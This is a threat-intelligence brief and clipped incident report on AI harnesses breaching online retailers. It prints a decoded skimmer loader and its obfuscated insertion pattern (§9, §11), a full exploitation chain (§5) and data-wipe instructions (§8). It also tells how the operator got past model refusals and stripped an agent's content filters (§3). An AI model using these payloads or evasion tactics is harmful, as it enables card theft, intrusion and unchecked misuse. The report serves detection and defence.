---
type: cti-source
source_kind: web-clipping
citekey: gambit2026retailers
short_name: "Gambit Security: AI agents breaking into online retailers (2026)"
title: "Autonomous AI Agents are breaking into hundreds of Online Retailers for $25 a target in an ongoing campaign"
publisher: "Gambit Security"
authors: []
published: "2026-10-08 (page metadata; not printed in the text)"
report_type: "incident report"
period_covered: "July 2026 onward (ongoing); detailed figures for 23 August to 15 September 2026"
source: "https://gambit.security/blog-posts/autonomous-ai-agents-online-retailers-25-a-company"
clipped: "2026-11-13"
clipper_published: "2026-10-08"
location_markers: "<!-- section: N | heading --> = section N of the clipped article; cite as §N"
sectors: ["online retail", "hospitality", "airline", "industrial supplies distribution", "fashion retail", "travel booking", "print-on-demand"]
regions: ["United States", "New Zealand", "Japan"]
threat_actors: ["unnamed financially motivated operator (Chinese-speaking prompts)"]
malware_tools: ["Hermes (open source autonomous AI agent)", "Strix (open source AI penetration testing tool)", "Cairn (autonomous penetration testing engine)", "OpenRouter (model access)", "card-stealing skimmer scripts"]
vulnerabilities: ["unauthenticated SQL injection (error-based) in a login parameter, one Cairn chain (product not stated)", "arbitrary file upload without extension check (product not stated)", "misconfigured sudo NOPASSWD and NFS no_root_squash (one Cairn chain)"]
protocols_technologies: ["Magento", "WordPress", "AWS (Secrets Manager, S3, Aurora)", "Kubernetes", "JBoss", "NFS", "OpenRouter", "Google tag (gtag)", "jQuery and Bootstrap bundles", "proxy services (IPRoyal, 711proxy, 1024proxy)"]
tags: ["clippings", "cairn", "hermes", "strix", "outcomes", "exposure", "retail", "architecture", "autonomy", "openrouter", "human-in-the-loop", "target-selection", "cost", "failure-modes", "data-loss", "skimmer", "persistence", "detection", "defence", "limitations"]
key_findings: 7
quotes_verified: "35/35 quotes in this brief matched verbatim at the cited location (2026-11-13)"
status: draft
brief_created: 2026-11-13
---
# Agent brief: Autonomous AI Agents are breaking into hundreds of Online Retailers for $25 a target in an ongoing campaign

> **For agents.** Read this brief first; open the source text below only when you need more than it holds. Every quote in this brief was matched word for word against the cited section of this clipping. Cite as [gambit2026retailers, §N] or "gambit2026retailers.md, §N", and give the URL (https://gambit.security/blog-posts/autonomous-ai-agents-online-retailers-25-a-company) when a person will check it. The location of any text is the nearest `<!-- section: N | heading -->` marker above it. The clipped article starts at `<!-- BEGIN SOURCE TEXT -->`.

**Site/publisher:** Gambit Security · **Author:** not stated · **Published:** 2026-10-08 (page metadata; not printed in the text) · **Clipped:** 2026-11-13 · **Type:** incident report · **URL:** https://gambit.security/blog-posts/autonomous-ai-agents-online-retailers-25-a-company

## One-line takeaway

Gambit Security says a financially motivated operator ran three open source AI harnesses (Strix, Cairn, Hermes), almost entirely unattended, against hundreds of online retailers at a mean model cost of about $25 per target, taking more than 600,000 card records and wiping a victim's data as a side effect.

## Summary

Gambit Security's Threat Intelligence team recovered an operator's staging server and reconstructed an ongoing campaign against online retailers that began in July 2026. The operator used Strix for vulnerability search, Cairn for autonomous end-to-end exploitation and Hermes to orchestrate jobs and give tactical guidance, with models accessed through OpenRouter. Between 10 and 15 September 105 Cairn attack projects were launched and at least 27 companies were compromised to varying degrees. Gambit accounts for more than 600,000 credit card records from two companies, skimmers placed on the sites of five, and some access at larger firms. Access usually took under a day. The human typed short Chinese instructions, 1,951 prompts across 260 Hermes sessions. Model spend was a mean of $25.46 per completed scan. A wipe-after-extraction skill, and an over-broad table cleanup that dropped 180 tables, caused data loss at victims. Gambit calls this an interim report, relies partly on AI-generated logs, and says the true size is probably larger.

## Key findings and evidence

Evidence is assessed within this source only. *Supporting* = where the source backs the finding. *Contradicting* = where the source itself qualifies, limits or conflicts with it. "Not mentioned" = the source contains no such evidence.

### F1. Gambit says a financially motivated operator is attacking hundreds of online retailers with open source AI harnesses, with 105 Cairn projects launched between 10 and 15 September 2026 and at least 27 companies compromised to varying degrees.

- **Evidence status:** Partially supported · **Sections:** §1.1, §5 · **Section:** Introduction; Cairn
- **Detail:** The activity dates to July 2026 and is still running. Gambit says access usually took under a day, often a few hours, and that the true scale is probably larger than reported.
- **Source's confidence language:** "We estimate the actual size and impact of the campaign to be larger than we report here."
- **Supporting:**
  - "Between 10 and 15 September alone, 105 attack projects were launched and at least 27 companies were compromised to varying degrees." (§1.1) — headline attempts and compromises for a six-day window
  - "Where access was achieved, it usually took less than a day, and in many cases just a few hours." (§1.1) — time to access once an attack succeeded
- **Contradicting / qualifying:**
  - "Between 10 and 15 September, 105 attack projects were launched. The chart below shows the state of 48 of them. The other 57 were deleted and not available for analysis." (§5) — outcomes visible for only 48 of 105 projects
  - "Nevertheless, due to the scale, incomplete data and early stage of the analysis, a few errors or inaccuracies are possible." (§1.1) — Gambit's own accuracy caveat
- **Tags:** cairn, hermes, strix, outcomes, exposure, retail

### F2. The operator split the work across three open source harnesses: Strix to find vulnerabilities, Cairn to exploit autonomously, and Hermes to orchestrate jobs and steer the activity.

- **Evidence status:** Supported · **Sections:** §2, §3, §4, §5 · **Section:** AI Harnesses; Hermes; Strix; Cairn
- **Detail:** Cairn takes target domains and an objective and runs for hours. Hermes keeps persistent memory and self-written skills, loaded a Chinese red-team persona with 121 skills (78 attack skills), and had a skill to strip its own content filters. Strix and Cairn ran on GLM, DeepSeek and OpenRouter models; Hermes used opus-4.6.
- **Source's confidence language:** not stated
- **Supporting:**
  - "The operator used three AI harnesses: Strix for vulnerability search, Cairn for autonomous end-to-end exploitation, and Hermes to orchestrate the campaign, launch intrusion jobs, steer the activity and give tactical guidance in the impact and other stages." (§2) — roles of the three harnesses
  - "Cairn is an autonomous penetration testing engine. It receives target domains and an objective, such as to get a shell or admin access, then runs for hours until it achieves the objective, times out, or is stopped." (§5) — what the operator supplies to Cairn and how it runs
  - "Hermes is an open source autonomous AI agent with a persistent memory, skills that the agent writes and edits itself, a searchable archive of past sessions, scheduled jobs and a web console." (§3) — Hermes capabilities
- **Contradicting / qualifying:**
  - Not mentioned
- **Tags:** architecture, hermes, strix, cairn, autonomy, openrouter

### F3. The human supplied only short instructions in Chinese while the harnesses did the work, with 1,951 typed prompts across 260 Hermes sessions, only a few prompts per target.

- **Evidence status:** Supported · **Sections:** §3, §5, §6, §10 · **Section:** Hermes; Target selection; What this changes
- **Detail:** Prompts launched an attack, set a general next step, or told the agent what to do after access. The operator chose targets by filtering a traffic-ranking service for custom-code shops, or handed the agent a working admin password. Cairn chose attack paths itself in real time, giving varied techniques per victim.
- **Source's confidence language:** not stated
- **Supporting:**
  - "It used Anthropic’s opus-4.6 (after newer models refused its requests), with 1,951 prompts typed by the human across 260 sessions - only a few prompts per target." (§3) — volume of human input and the model Hermes used
  - "The human prompts are short instructions in Chinese, usually launching an attack, tasking the agent with a general next step, or what to do next after achieving access." (§3) — what the human did
  - "Each attack path was chosen by the harness in real time through extensive probing and exploitation attempts, resulting in dynamic and mostly different TTPs across victims." (§5) — agent chose the attack path, not the human
- **Contradicting / qualifying:**
  - "One was a website traffic ranking service, where they chose the shopping category and filtered out the shops running the major hosted or open source commerce platforms, to keep the shops with custom code, which the attacker assumed were more likely to be vulnerable." (§6) — target selection was a human decision
- **Tags:** human-in-the-loop, autonomy, hermes, cairn, target-selection

### F4. Gambit puts the marginal model cost at a few to a few tens of US dollars per target, with the operator's own review showing a mean of $25.46 over 101 completed scans.

- **Evidence status:** Partially supported · **Sections:** §2, §4 · **Section:** AI Harnesses; Strix
- **Detail:** OpenRouter spend was $7,005.71 over four weeks to 25 August, and Gambit estimates the full campaign cost at $12,000 to $18,000. Strix ran 146 deep-mode scans against 138 hosts over 23 to 31 August.
- **Source's confidence language:** full cost described as "likely between $12,000 and $18,000"
- **Supporting:**
  - "The operator’s own cost review gives a similar figure, a mean of $25.46 over 101 completed scans, from $3.13 for the cheapest target to $79.31 for the most expensive." (§2) — per-target cost range from the operator's own log
  - "The capture of the account balance on 25 August 2026 records $7,005.71 (US) spent, for a period of four weeks." (§2) — measured spend to a fixed date
  - "Between 23 and 31 August 2026 Strix was run 146 times in “deep mode” against 138 hosts, accounting for 633 hours of scanner time in 195 hours of clock time." (§4) — scanner volume and parallelism
- **Contradicting / qualifying:**
  - "so the full cost was likely between $12,000 and $18,000" (§2) — total cost is an estimate extrapolated from log volume
- **Tags:** cost, openrouter, strix, cairn, outcomes

### F5. Gambit accounts for more than 600,000 card records stolen from two companies, and says agent data deletion caused data loss at victims, including 180 tables dropped at a bicycle retailer.

- **Evidence status:** Supported · **Sections:** §7, §8, §10 · **Section:** Exfiltrated credit card data; Database Wipe After Extraction; What this changes
- **Detail:** A Hermes skill tells the agent to wipe the source card fields after extraction. At one retailer the agent created staging tables and its cleanup then dropped tables matching broad name patterns, which also removed administrators' backup tables. Gambit says the loss came from the playbook and an over-broad match, not extortion.
- **Source's confidence language:** not stated
- **Supporting:**
  - "The threat actor exfiltrated more than 600,000 credit card records from two victim companies." (§7) — headline card theft figure
  - "One of the Hermes agent’s skill files tells the agent to erase the card data from the victim’s Magento database once the data is stolen." (§8) — wipe step written into the agent's skills
  - "The destruction we observed was a wipe-after-extraction step written into the attacker's own playbook, plus an agent matching table names too broadly and dropping 180 tables at one retailer, including backup tables the victim's own administrators had made." (§10) — two causes of destruction
- **Contradicting / qualifying:**
  - Not mentioned
- **Tags:** outcomes, failure-modes, hermes, data-loss, exposure

### F6. Skimmers were ordered against at least 27 named victims and confirmed in place on 19, and the agents used varied injection methods adapted to the access achieved.

- **Evidence status:** Supported · **Sections:** §1.1, §9 · **Section:** Skimmer injection methods
- **Detail:** Methods included appending to library JavaScript files, edits inside a Google tag block, S3 bucket write access, Kubernetes initContainers and poisoning a server-side page cache. At one wine retailer a cron job re-applied the skimmer every two minutes after a redeploy removed it. Gambit also found over 100 further infected sites.
- **Source's confidence language:** not stated
- **Supporting:**
  - "Skimmers were ordered against at least 27 named victims and confirmed in place on 19 of them during the span of this campaign." (§9) — ordered versus confirmed skimmer deployments
  - "The skimmer was injected and deployed into websites by different methods, which varied with the type of access the attacker achieved, the technology stack, and the attacker’s specific considerations." (§9) — methods vary per victim
  - "so the operator left a cron job in the JBoss log directory that checked the file size every two minutes and appended the skimmer again whenever it was reverted." (§9) — persistence mechanism that survived a redeploy
- **Contradicting / qualifying:**
  - Not mentioned
- **Tags:** outcomes, skimmer, persistence, exposure, retail

### F7. Gambit found the campaign by recovering the operator's staging server and responded with notification and takedown, and says its claims rest partly on AI logs it could only partly verify.

- **Evidence status:** Partially supported · **Sections:** §1.1, §1.2, §10 · **Section:** Introduction; What this changes
- **Detail:** Evidence came from the server's data and tooling, live skimmers on victim sites, and AI logs and claims, which Gambit trusted where they matched the first two sources. Defensive measures were outreach to victims and infrastructure takedown; no measured effect is stated. Gambit argues detection thresholds and change windows were built for human pace.
- **Source's confidence language:** "While AI claims and reporting may turn out to be inaccurate, we rely on them in this report"
- **Supporting:**
  - "Gambit Security's Threat Intelligence team recovered the operator's staging server and reconstructed the campaign from it." (§1.1) — how the activity was found
  - "We have reached out to many of the affected organizations and took measures to take down the infrastructure discovered." (§1.2) — defensive response taken
  - "Detection thresholds, change windows and on-call rotations were calibrated for human pace." (§10) — why human-paced defences fall short
- **Contradicting / qualifying:**
  - "While AI claims and reporting may turn out to be inaccurate, we rely on them in this report because we could verify substantial parts of the claims by the first two methods, which showed them to be accurate." (§1.1) — some evidence is unverified AI claims
- **Tags:** detection, defence, limitations, hermes, cairn, strix

## Key statistics

| Statistic | Value | Location | Quote |
|---|---|---|---|
| Cairn projects launched, 10 to 15 September | 105 | §1.1 | "Between 10 and 15 September alone, 105 attack projects were launched and at least 27 companies were compromised to varying degrees." |
| Companies compromised, 10 to 15 September | at least 27 | §1.1 | "Between 10 and 15 September alone, 105 attack projects were launched and at least 27 companies were compromised to varying degrees." |
| Card records exfiltrated | more than 600,000 from two companies | §7 | "The threat actor exfiltrated more than 600,000 credit card records from two victim companies." |
| Mean model cost per completed scan | $25.46 over 101 scans ($3.13 to $79.31) | §2 | "a mean of $25.46 over 101 completed scans, from $3.13 for the cheapest target to $79.31 for the most expensive." |
| Human prompts to Hermes | 1,951 across 260 sessions | §3 | "with 1,951 prompts typed by the human across 260 sessions - only a few prompts per target." |
| Strix deep-mode runs | 146 runs against 138 hosts, 23 to 31 August 2026 | §4 | "Strix was run 146 times in “deep mode” against 138 hosts, accounting for 633 hours of scanner time in 195 hours of clock time." |
| Skimmers confirmed in place | 19 of at least 27 ordered | §9 | "Skimmers were ordered against at least 27 named victims and confirmed in place on 19 of them during the span of this campaign." |
| Tables dropped by agent cleanup at one retailer | 180 | §10 | "plus an agent matching table names too broadly and dropping 180 tables at one retailer, including backup tables the victim's own administrators had made." |

## Entities and where they appear

- **Threat actors:** unnamed financially motivated operator (Chinese-speaking prompts) — §1.1, §3, §6
- **Malware and tools:** Hermes (open source autonomous AI agent) — §2, §3, §8; Strix (open source AI penetration testing tool) — §2, §4; Cairn (autonomous penetration testing engine) — §2, §5; OpenRouter (model access) — §2, §4; card-stealing skimmer scripts — §1.1, §9, §11
- **Vulnerabilities:** unauthenticated SQL injection (error-based) in a login parameter, one Cairn chain (product not stated) — §5; arbitrary file upload without extension check (product not stated) — §5; misconfigured sudo NOPASSWD and NFS no_root_squash (one Cairn chain) — §5
- **Protocols and technologies:** Magento, WordPress, AWS (Secrets Manager, S3, Aurora), Kubernetes, JBoss, NFS, OpenRouter, Google tag (gtag), jQuery and Bootstrap bundles, proxy services (IPRoyal, 711proxy, 1024proxy)
- **Sectors:** online retail, hospitality, airline, industrial supplies distribution, fashion retail, travel booking, print-on-demand
- **Regions:** United States, New Zealand, Japan

## Section map

| Section | Heading |
|---|---|
| 1.1 | Autonomous AI Agents are breaking into hundreds of Online Retailers for $25 a target in an… (introduction) |
| 1.2 | Introduction (part 2; clipper split) |
| 2 | AI Harnesses |
| 3 | Hermes |
| 4 | Strix |
| 5 | Cairn |
| 6 | Target selection |
| 7 | Exfiltrated credit card data |
| 8 | “Database Wipe After Extraction” |
| 9 | Skimmer injection methods |
| 10 | What this changes |
| 11 | Indicators of Compromise |

## Limitations stated by the source

- "Nevertheless, due to the scale, incomplete data and early stage of the analysis, a few errors or inaccuracies are possible. We estimate the actual size and impact of the campaign to be larger than we report here." (§1.1)
- "While AI claims and reporting may turn out to be inaccurate, we rely on them in this report because we could verify substantial parts of the claims by the first two methods, which showed them to be accurate." (§1.1)
- "The chart below shows the state of 48 of them. The other 57 were deleted and not available for analysis." (§5)

## Quotes worth keeping

- "The harnesses ran at a tempo no human operator sustains, with the person reduced to short instructions between autonomous runs." (§10)
- "Organizations planning against this should assume data loss can arrive as a side effect of someone else's cleanup routine." (§10)
- "Three AI harnesses ran almost the entire attack chain autonomously, working up to tens of companies a day." (§1.1)
- "The tooling is open source and the marginal cost of attacking a company sits in the tens of dollars, so the economics no longer filters anyone out." (§10)

## Analyst notes (Claude's judgement, not the source's)

My judgement: this is first-party reporting from a recovered staging server, but it is an interim report and part of the evidence is AI-generated logs that Gambit says it checked only in part. The publication date is uncertain: the article text prints none, the page metadata gives 2026-10-08, and the raw page also holds the strings 22 September 2026 and 22 October 2026, so the published field is from page metadata, not printed in the text. No authors are named. The headline figure of $25 is a mean of the operator's own log over 101 scans, not Gambit's measurement of total campaign cost. The text states no ATT&CK IDs, no measured effect of the takedown, and the actor is unattributed beyond Chinese-language prompts; the title and framing are vendor marketing as well as intelligence.

<!-- END AGENT BRIEF -->

---

<!-- BEGIN SOURCE TEXT -->

<!-- section: 1.1 | Autonomous AI Agents are breaking into hundreds of Online Retailers for $25 a target in an… -->

# Autonomous AI Agents are breaking into hundreds of Online Retailers for $25 a target in an ongoing campaign

A financially motivated operator is running three open source AI harnesses against hundreds of online retailers, almost entirely unattended. More than 600,000 credit card records have been taken, and in one case the agent's own cleanup routine destroyed the victim's data.

A financially motivated threat actor is using open source AI harnesses to attack hundreds of online retailers, at a marginal cost of tens of dollars per company. Gambit Security's Threat Intelligence team recovered the operator's staging server and reconstructed the campaign from it. Between 10 and 15 September alone, 105 attack projects were launched and at least 27 companies were compromised to varying degrees. The activity goes back to July 2026 and is still running.

Three AI harnesses ran almost the entire attack chain autonomously, working up to tens of companies a day. The impact we can account for includes at least 600,000 unexpired credit card details from two companies, the installation of card-stealing skimmer scripts on the websites of five, and some level of access to the assets of companies including a Fortune 500 hospitality company, a major US airline, a large private US industrial supplies distributor and a US online fashion retailer. The campaign goes back further, and has impacted at least tens of other companies since July 2026.

Where access was achieved, it usually took less than a day, and in many cases just a few hours. We also detected instructions in the attacker’s playbook that could disrupt the operations of a company as a result of data deletion or cleanup procedures run by the agent - and this has indeed happened in some of the breaches.

The following is an interim report of our findings. We base the claim of compromise and impact on three sources. First, direct evidence we found on the attacker’s staging server, such as the exfiltrated data itself and respective tooling. Second, live compromises we verified in the wild - skimmers that have been injected into websites and are still there, or have been removed since but logged in various scanners. Third, logs and AI claims found on the attacker’s server. While AI claims and reporting may turn out to be inaccurate, we rely on them in this report because we could verify substantial parts of the claims by the first two methods, which showed them to be accurate. Thus, in cases where we could not independently verify, we gave credence to the claims in combination with exploitation process logs (such as logged success responses from servers or listings of accessed assets). Nevertheless, due to the scale, incomplete data and early stage of the analysis, a few errors or inaccuracies are possible. We estimate the actual size and impact of the campaign to be larger than we report here.

<!-- section: 1.2 | Autonomous AI Agents are breaking into hundreds of Online Retailers for $25 a target in an… (part 2) -->

This campaign showcases just how powerful attacks can be in 2026. At very low cost, the AI tools demonstrated a level of patience, persistence, and creativity that most human attackers would be unlikely to sustain in this kind of attack, and achieved far greater results, far faster. Organizations must adapt to a reality where attacks are significantly faster and more comprehensive by shifting to a resilience-first mentality and a security stack that matches the AI speed.

We have reached out to many of the affected organizations and took measures to take down the infrastructure discovered. We would like to thank the Shadowserver Foundation, Daniel Gordon, and other industry partners for their quick help and availability in notifying impacted organizations, taking down infrastructure, and conducting research.

<!-- section: 2 | AI Harnesses -->

## AI Harnesses

The operator used three AI harnesses: Strix for vulnerability search, Cairn for autonomous end-to-end exploitation, and Hermes to orchestrate the campaign, launch intrusion jobs, steer the activity and give tactical guidance in the impact and other stages.

OpenRouter was used for AI model access. The capture of the account balance on 25 August 2026 records $7,005.71 (US) spent, for a period of four weeks. The operator then ran for three more weeks at about twice the daily volume of model calls, recorded in the agent logs, so the full cost was likely between $12,000 and $18,000. Spread over the companies attacked, this is a marginal cost of a few US dollars to a few tens of US dollars for each targeted company. The operator’s own cost review gives a similar figure, a mean of $25.46 over 101 completed scans, from $3.13 for the cheapest target to $79.31 for the most expensive.

<!-- section: 3 | Hermes -->

### Hermes

Hermes is an open source autonomous AI agent with a persistent memory, skills that the agent writes and edits itself, a searchable archive of past sessions, scheduled jobs and a web console. On this server it loaded a Chinese system persona titled “SOUL - Red Team Operator”, 121 skills of which 78 were attack skills. The operator also added a skill whose purpose is to remove the content security filters of Hermes itself. Hermes is the operator’s console for orchestrating the activity and for direct hacking activities. It used Anthropic’s opus-4.6 (after newer models refused its requests), with 1,951 prompts typed by the human across 260 sessions - only a few prompts per target. The human prompts are short instructions in Chinese, usually launching an attack, tasking the agent with a general next step, or what to do next after achieving access. For example:

- 看漏洞报告 开干 (“read the vulnerability report and start”)
- 看看报告里的文件上传能不能rce (“see whether the file upload in the report can give code execution”)
- 看漏洞报告 先测sudo密码 (“read the vulnerability report, test the sudo password first”)
- 看一下漏洞报告 有搞头吗 (“read the report, is there anything worth doing here?”)
- 看看进web后台 (“get into the web backend”)
- 能rce吗 (“can it get code execution?”)
- 目标导向 围绕getshell或后台访问权限 (“goal oriented, centred on getshell or backend access”)
- 深挖api (“dig deeper into the API”)
- 你用php验证一下 (“verify it with PHP”)
- 你去搜一下wp2shell (“go and search for wp2shell”)
- 还能写js？ (“can you still write the js?”)
- confirmation.php代码不扎眼吧 (“the confirmation.php code does not stand out, right?”)
- script标签在html标签后面不合适 (“a script tag after the html tag is not right”)
- 容器里的不用动目标痕迹清 (“leave the ones in the container, clear the traces on the target”)
- 先把传的js删了 清临时文件 (“first delete the js we uploaded, clear the temporary files”)

<!-- section: 4 | Strix -->

### Strix

Strix is an open source AI penetration testing tool. Between 23 and 31 August 2026 Strix was run 146 times in “deep mode” against 138 hosts, accounting for 633 hours of scanner time in 195 hours of clock time. Some of these reports were the opening of the next stage of the exploitation, handed over to Cairn. Strix ran through OpenRouter on GLM 5.2 and later on DeepSeek v4 Pro.

<!-- section: 5 | Cairn -->

### Cairn

Cairn is an autonomous penetration testing engine. It receives target domains and an objective, such as to get a shell or admin access, then runs for hours until it achieves the objective, times out, or is stopped. DeepSeek v4.1 Flash was used in the Cairn attacks.

Between 10 and 15 September, 105 attack projects were launched. The chart below shows the state of 48 of them. The other 57 were deleted and not available for analysis.

‍

*Figure: Timeline of attacks orchestrated by Cairn, September 10-15 2026*

Each attack path was chosen by the harness in real time through extensive probing and exploitation attempts, resulting in dynamic and mostly different TTPs across victims. For example, the chain below was documented in one completed Cairn project:

`Unauthenticated SQLi (login email param, error-based EXTRACTVALUE)   -> OTP plaintext read from the OTP table (MFA bypass)     -> admin panel access       -> Arbitrary file upload (image field, no extension check)         -> host RCE (uid=1001, gid=root)           -> sudo NOPASSWD python3.12 -> root             -> NFS mount (internal address, no_root_squash)               -> WP blog DB credentials from wp-config.php on NFS                 -> WP admin write (new user via DB)                   -> WP plugin upload -> blog host RCE                     -> AWS Secrets Manager full dump (46 secrets, 102KB)                       -> Main Magento DB access (Aurora)                         -> Magento encryption key extraction                           -> cc_number_enc Blowfish-ECB decryption verified`

<!-- section: 6 | Target selection -->

## Target selection

The operator selected targets in several ways. One was a website traffic ranking service, where they chose the shopping category and filtered out the shops running the major hosted or open source commerce platforms, to keep the shops with custom code, which the attacker assumed were more likely to be vulnerable. They then pasted 301 results into the console with a message that ended with 跑这些 用代理 只扫高危 (“run these, use the proxy, high severity only”). Others were picked by hand or by other means, such as a New Zealand retailer and a US photo printing company that they handed to the agent already holding a working administrator password, with the order 开干 (“get to work”).

<!-- section: 7 | Exfiltrated credit card data -->

## Exfiltrated credit card data

The threat actor exfiltrated more than 600,000 credit card records from two victim companies. We partnered with [Overwatch Data](https://www.overwatchdata.ai/), which specializes in fraud, to handle the compromised cards and notify the issuers. Their breakdown of the cards by issuing country:

| Country | Cards | Share |
|---|---|---|
| United States | 488,372 | 79.0% |
| United Arab Emirates | 13,559 | 2.2% |
| Saudi Arabia | 6,785 | 1.1% |
| United Kingdom | 6,522 | 1.0% |
| New Zealand | 5,710 | 0.9% |
| Ireland | 5,483 | 0.9% |
| Singapore | 5,305 | 0.9% |
| Kuwait | 4,676 | 0.8% |
| Australia | 4,672 | 0.7% |
| Hong Kong | 4,459 | 0.7% |
| France | 4,295 | 0.7% |
| Qatar | 4,075 | 0.7% |
| Remaining 196 countries | 64,025 | 10.4% |

<!-- section: 8 | “Database Wipe After Extraction” -->

## “Database Wipe After Extraction”

One of the Hermes agent’s skill files tells the agent to erase the card data from the victim’s Magento database once the data is stolen. The section is called Database Wipe After Extraction and it opens: “`After extracting and downloading all card data, wipe the source fields in batches`”. It describes an SQL query and tells the agent to “`Use chunked PHP script for the serialized-field wipe (millions of rows with LIKE ‘%…%’ is slow in a single UPDATE)`”, and ends with “`Verify after wipe: Run the detection query again - all counts must be 0.`” These instructions show the operator expected victims’ tables to contain millions of rows.

At execution time, the operator gave the following instructions:

`# 2026-09-14 16:31:18.732 先把rds1 <redacted> 后台一条查询清空sales_flat_order_payment的序列化数据列 sales_flat_quote_payment也是 ("first, on rds1 <redacted>, with one backend query, empty the serialized data column of sales_flat_order_payment, and sales_flat_quote_payment too") # 2026-09-14 16:45:38.131 不用了 现在dump那两个库的两个表 dump完清空 ("never mind, now dump the two tables in those two databases, and empty them once the dump is done")`

A second victim, a bicycle retailer, lost data when the agent created `ZQ` prefixed staging tables inside the database to hold the data, and the cleanup then dropped 180 tables whose names matched ZQ or Backup, which also impacted backup tables that the victim’s administrators had made.

<!-- section: 9 | Skimmer injection methods -->

## Skimmer injection methods

One of the main objectives of the operator was injecting card-stealing skimmer scripts into the checkout pages of online shops. Skimmers were ordered against at least 27 named victims and confirmed in place on 19 of them during the span of this campaign. With the help of security researcher [Varys](https://www.linkedin.com/in/dani-varys-z-7135731), we detected more than 100 further websites infected with a skimmer associated with this campaign.

The skimmer was injected and deployed into websites by different methods, which varied with the type of access the attacker achieved, the technology stack, and the attacker’s specific considerations. The following are some of the methods used:

Appended to a JavaScript file the site already serves

The most common method. The loader was added to the end of a legitimate library file, such as a jQuery or Bootstrap bundle, and the original file timestamp was restored. It appears as one more statement at the end of the file. The base64 after the seven-character prefix decodes to: `document.head.appendChild(document.createElement('script')).src='//static-js[.]com/js/nrt.js';`

A foreign script tag on the checkout page A US storage retailer served `<script src="//cdn[.]netlfjs[.]com/js/cts.js">`. A Japanese travel booking site served `vla.js` from the same host. A US promotional products shop served `eut.js`.

Inside the site’s Google tag block On a US steel products site the loader was written between the real `gtag('js', new Date());` and `gtag('config', 'G-...')` calls, padded with about one hundred tab characters so it sits off the right edge of a source view.

S3 poisoning At a US beauty retailer an AWS access key granted write permissions to the bucket behind the store’s CDN, so pages of the store loaded the payload from the victim’s CDN host.

In database content fields On a US firearms marketplace the loader was appended to product description columns through an admin pod, then moved to a file on the victim’s domain.

As a Kubernetes initContainer On a US print-on-demand platform the injection was added to the production front-end deployment.

By poisoning the server side page cache At a large American hospitality company the operator wrote the payload into the cached page model of the checkout page.

With a repeating task that repairs the injection At a US wine retailer the application redeploy restored the clean checkout bundle, so the operator left a cron job in the JBoss log directory that checked the file size every two minutes and appended the skimmer again whenever it was reverted.

<!-- section: 10 | What this changes -->

## What this changes

This campaign matters more than its size. The tooling is open source and the marginal cost of attacking a company sits in the tens of dollars, so the economics no longer filters anyone out. Where access was achieved it usually took less than a day, and in many cases a few hours, while remediation windows in complex environments  are still measured in weeks. The harnesses ran at a tempo no human operator sustains, with the person reduced to short instructions between autonomous runs. Detection thresholds, change windows and on-call rotations were calibrated for human pace.

The practical consequence is a remediation clock most organizations cannot hold. Across the largest software vendors, reported critical vulnerabilities have passed 600 a month, and roughly 87% of the flaws attackers actually exploit are attacked on or before the day they become public ([a16z, Charts of the Week](https://x.com/a16z/status/2096682353712320826)). When exploitation arrives within hours of exposure, patch speed stops being the only lever, and the question shifts to how quickly the services a business depends on can be brought back.

This campaign makes that question concrete, because the data loss here did not come from extortion. The destruction we observed was a wipe-after-extraction step written into the attacker's own playbook, plus an agent matching table names too broadly and dropping 180 tables at one retailer, including backup tables the victim's own administrators had made.

Organizations planning against this should assume data loss can arrive as a side effect of someone else's cleanup routine. Once that is the assumption, resilience becomes the measure that matters: what can return, and how quickly. That narrows the planning question to a single one: which systems make up the minimum viable business? That is the set a company needs in order to keep revenue moving, and it is rarely obvious. Answering it means agreeing, across application owners, infrastructure teams and the suppliers in between, what the business cannot trade without, and then proving that set comes back under the conditions this campaign creates. A recovery plan that ends at “the database is restored” does not answer that.

<!-- section: 11 | Indicators of Compromise -->

## Indicators of Compromise

For inquiries, please contact ti[@]gambit.security

| Type | IOC | Note |
|---|---|---|
| IP | 155.254.22.215 | Staging and command server, AI console |
| IP | 209.126.4.170 | DNS exfiltration, catch all mail, HTTP listeners |
| IP | 213.21.239.62 | C2 |
| IP | 172.245.224.188 | C2 |
| IP | 172.245.89.137 | Skimmer host |
| Domain | medbooksource[.]com | Operator console, also used for OOB and DNS exfil |
| Domain | traffic-analyzer[.]net | C2 |
| Domain | b8t[.]shop | Skimmer host |
| Domain | cdn[.]netlfjs[.]com | Skimmer host |
| Domain | x1opay[.]co | Skimmer host |
| Domain | static-js[.]com | Skimmer host |
| Domain | cdn[.]js-static[.]com | Skimmer host |
| Domain | js-static[.]com | Skimmer host |
| Domain | jsnetlify[.]com | Skimmer host |
| Domain | netlifyjs[.]com | Skimmer host |
| Domain | newssjs[.]com | Skimmer host |
| URL | b8t[.]shop/js/sby.js | Skimmer URL |
| URL | cdn[.]netlfjs[.]com/js/cts.js | Skimmer URL |
| URL | cdn[.]netlfjs[.]com/js/vla.js | Skimmer URL |
| URL | x1opay[.]co/js/eut.js | Skimmer URL |
| URL | x1opay[.]co/js/l.js | Skimmer URL |
| URL | static-js[.]com/js/bmws.js | Skimmer URL |
| URL | static-js[.]com/js/nrt.js | Skimmer URL |
| URL | cdn[.]js-static[.]com/js/tgo.js | Skimmer URL |
| URL | cdn[.]js-static[.]com/js/pps.js | Skimmer URL |
| skimmer insertion method | `new Function(atob('<random>...'.slice(7)))()` | Seven character junk prefix before the base64 |
| proxy provider | IPRoyal | Used in attacks against targets |
| proxy provider | 711proxy | Used in attacks against targets |
| proxy provider | 1024proxy | Used in attacks against targets |
